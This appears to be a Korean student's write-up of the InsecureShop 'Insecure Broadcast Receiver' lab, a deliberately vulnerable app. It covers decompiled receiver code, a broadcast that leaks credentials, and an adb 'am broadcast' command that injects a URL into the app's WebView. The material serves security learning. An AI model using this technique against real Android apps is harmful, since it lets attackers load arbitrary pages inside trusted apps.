# [InsecureShop] 9. Insecure Broadcast Receiver (취약한 브로드캐스트 리시버)

- **취약점 유형:** Insecure Broadcast Receiver
- **사용 도구:** JADX / ADB
- **CWE:** CWE-925 (Improper Verification of Intent by Broadcast Receiver)

---

## 1. Description (문제 개요)

An exported activity registers a broadcast during onCreate method execution. An attacker can trigger this broadcast and provide arbitrary URL in 'web_url' parameter.

> export된 액티비티가 onCreate 실행 중 브로드캐스트를 등록한다. 공격자는 이 브로드캐스트를 실행하고 'web_url' 매개변수에 임의의 URL을 넣을 수 있다.
> 

## 2. 분석 및 풀이 과정

![image.png](images/image.png)

`broadcast` 키워드로 싹 검사

![image.png](images/image_1.png)

`web_url` 키워드로 싹 검사

https://leevisual.tistory.com/210

> 
> 
> 
> BroadcastReceiver 는 안드로이드 4대 컴퍼넌트중 하나로 기기에서 발생하는 브로드캐스트 정보중 등록된 액션/메시지를 수신하는 컴포넌트 이다.
> 

https://github.com/woowacourse-study/2025-mondroid-study/discussions/15

![image.png](images/image_2.png)

> 앱 외부로부터 민감한 브로드캐스트를 수신하거나 송신할 경우 보안 위험이 있음. 이 경우 권한 부여 (permission), LocalBroadcastManager, Context.sendBroadcast(Intent, permission) 등을 사용해야 한다.
> 

![image.png](images/image_3.png)

`web_url`이 파라미터인 경우를 찾음

`CustomReceiver`로 이동

```java
package com.insecureshop;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.os.Bundle;
import kotlin.Metadata;
import kotlin.text.StringsKt;

/* JADX INFO: compiled from: CustomReceiver.kt */
/* JADX INFO: loaded from: classes.dex */
@Metadata(bv = {1, 0, 3}, d1 = {"\u0000\u001e\n\u0002\u0018\u0002\n\u0002\u0018\u0002\n\u0002\b\u0002\n\u0002\u0010\u0002\n\u0000\n\u0002\u0018\u0002\n\u0000\n\u0002\u0018\u0002\n\u0000\u0018\u00002\u00020\u0001B\u0005¢\u0006\u0002\u0010\u0002J\u001c\u0010\u0003\u001a\u00020\u00042\b\u0010\u0005\u001a\u0004\u0018\u00010\u00062\b\u0010\u0007\u001a\u0004\u0018\u00010\bH\u0016¨\u0006\t"}, d2 = {"Lcom/insecureshop/CustomReceiver;", "Landroid/content/BroadcastReceiver;", "()V", "onReceive", "", "context", "Landroid/content/Context;", "intent", "Landroid/content/Intent;", "app_debug"}, k = 1, mv = {1, 1, 16})
public final class CustomReceiver extends BroadcastReceiver { // BroadcastReceiver를 상속받음
    @Override // android.content.BroadcastReceiver
    public void onReceive(Context context, Intent intent) {
        Bundle extras;
        String stringExtra = (intent == null || (extras = intent.getExtras()) == null) ? null : extras.getString("web_url");
        String str = stringExtra;
        if (!(str == null || StringsKt.isBlank(str))) {
            Intent intent2 = new Intent(context, (Class<?>) WebView2Activity.class);
            intent2.putExtra("url", stringExtra);
            if (context != null) {
                context.startActivity(intent2);
            }
        }
    }
}
```

`onReceive`라는 메서드가 있고
`intent.getExtras())`가 null이거나 그냥 인텐트가 null이면 null반환, 아니면 `extras.getString(”web_url”)`을 함

**** BroadcastReceiver를 상속받음 ** ← 나중에 안 사실**

![image.png](images/image_4.png)

CustomReceiver 객체 만드는 곳을 찾음

customReceiver 객체에 IntentFilter를 부여 `com.insecureshop.CUSTOM_INTENT` 인 브로드캐스트가 오면 발동하는거임 근데 그게 onReceive인거임 `CustomReceiver`클래스 에서 정의해놨음

그럼 “com.insecureshop.CUSTOM_INTENT”를 전역검색하면 될 듯?

![image.png](images/image_5.png)

없음

`sendBroadcast`를 검색

![image.png](images/image_6.png)

sendBroadcast하는 메서드

- reqeustPinShortcut
- onSendData
- onClick

눈에띄는 거 2개

### onSendData

```java
public final void onSendData(View view) {
        Intrinsics.checkParameterIsNotNull(view, "view");
        String userName = Prefs.INSTANCE.getUsername();
        if (userName == null) {
            Intrinsics.throwNpe();
        }
        String password = Prefs.INSTANCE.getPassword();
        if (password == null) {
            Intrinsics.throwNpe();
        }
        Intent intent = new Intent("com.insecureshop.action.BROADCAST");
        intent.putExtra("username", userName);
        intent.putExtra("password", password);
        sendBroadcast(intent);
        TextView textView = (TextView) _$_findCachedViewById(R.id.textView);
        Intrinsics.checkExpressionValueIsNotNull(textView, "textView");
        textView.setText("InsecureShop is an intentionally designed vulnerable android app built in Kotlin.");
    }
```

### onClick

```java
@Override // android.view.View.OnClickListener
public final void onClick(View it) {
    Intent intent = new Intent("com.insecureshop.action.PRODUCT_DETAIL");
    intent.putExtra("url", prodDetail.getUrl());
    context.sendBroadcast(intent);
}
```

![image.png](images/image_7.png)

onSendData()가 들어있는 곳은 `AboutUsActivity`임
이것은 `exported="true"`

그럼 제삼자 앱에서 액티비티 호출해서 인텐트 보내면 되겠는데 → 안됨 왜 ? 몰라 

```java
@Override // androidx.appcompat.app.AppCompatActivity, androidx.fragment.app.FragmentActivity, androidx.activity.ComponentActivity, androidx.core.app.ComponentActivity, android.app.Activity
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_about_us);
        CustomReceiver customReceiver = new CustomReceiver();
        this.receiver = customReceiver;
        if (customReceiver == null) {
            Intrinsics.throwUninitializedPropertyAccessException("receiver");
        }
        registerReceiver(customReceiver, new IntentFilter("com.insecureshop.CUSTOM_INTENT"));
    }
```

`registerReceiver(arg1, arg2)`에서:

- `arg1` = 받을 receiver 객체 (`customReceiver`)
- `arg2` = 받을 조건 (`IntentFilter("com.insecureshop.CUSTOM_INTENT")`)

**→ arg1 receiver를 arg2 조건으로 등록한다는 뜻**

‘그래서 CUSTOM_INTENT속성에 있는 브로드캐스트가 오면 해당 객체로 전달해라’

![image.png](images/image_8.png)

putExtra로 url에 stringExtra를 쑤셔넣음

StringExtra는 앞에 나왔던 web_url의 값임

`Intent intent2 = new Intent(context, (Class<?>) WebView2Activity.class);`

`new Intent(arg1, arg2)`는 arg1이 arg2를 열 때 사용할 Intent를 만드는 거

→ intent2라는 인텐트 생성 근데 context가 WebView2Activity.class를 열 때 사용할 인텐트를 만드는거임

```java
@Override // android.view.View.OnClickListener
public final void onClick(View it) {
    Intent intent = new Intent("com.insecureshop.action.PRODUCT_DETAIL");
    intent.putExtra("url", prodDetail.getUrl());
    context.sendBroadcast(intent);
}
```

get

WebView2Activity를 분석

```java
String queryParameter = data != null ? data.getQueryParameter("url") : null;
if (!(queryParameter == null || StringsKt.isBlank(queryParameter))) {
    Intent intent4 = getIntent();
    Intrinsics.checkExpressionValueIsNotNull(intent4, "intent");
    Uri data2 = intent4.getData();
    webview.loadUrl(data2 != null ? data2.getQueryParameter("url") : null);
    return;
}
```

url 파라미터를 받아서 getQuery하는 거 같음

![image.png](images/image_9.png)

![image.png](images/image_10.png)

adb shell broadcast -es 

<aside>

- Broadcast Extra 실행

adb shell am broadcast -a ${action_name} -es ${extra_key} ${extra_string_value}

adb shell am broadcast -a ${action_name} -ez ${extra_key} ${extra_boolean_value}

adb shell am broadcast -a ${action_name} -ei ${extra_key} ${extra_int_value}

</aside>

트리거하려면

1. extra_key → web_url이어야 함

→ am broadcast -a android.intent.action.VIEW -es web_url https://google.com

하 -es가 아니라 `—-es`잖아요선생님

am broadcast -a com.insecureshop.CUSTOM_INTENT --es web_url https://google.com

![image.png](images/image_11.png)

## 3. Impact (파급효과)

**실제로 가능한 것**

- 웹뷰로 구글을 불러올 수 있었음

## 4. 회고

- 새롭게 알게 된 개념이나 기술 → 브로드캐스트를 받아서 전달하는데 왜 그렇게 설계하는지 모르겠음 어떤 기능이길래 그렇게 설계를 한건지? 억지로 취약하게 만든게 아닌가? 라는 생각이 들었음
- 풀이 과정에서 어려웠던 점 → 함수가 너무 많음 커스텀 메서드에서 또 뭘 호출하는데 그것도 커스텀이야 → 끝이없음 심지어 내가 분석하고 있는게 헛걸음. 쓸데없는 삽질이었을수도있다는거임
- 추가로 공부하고 싶은 내용 → 개념 공부가 많이 부족함을 느낌
**OWASP Mobile Top 10 (2024):** M8 – Security Misconfiguration (보안 구성 오류)

**참고 자료** (필요시 추가)
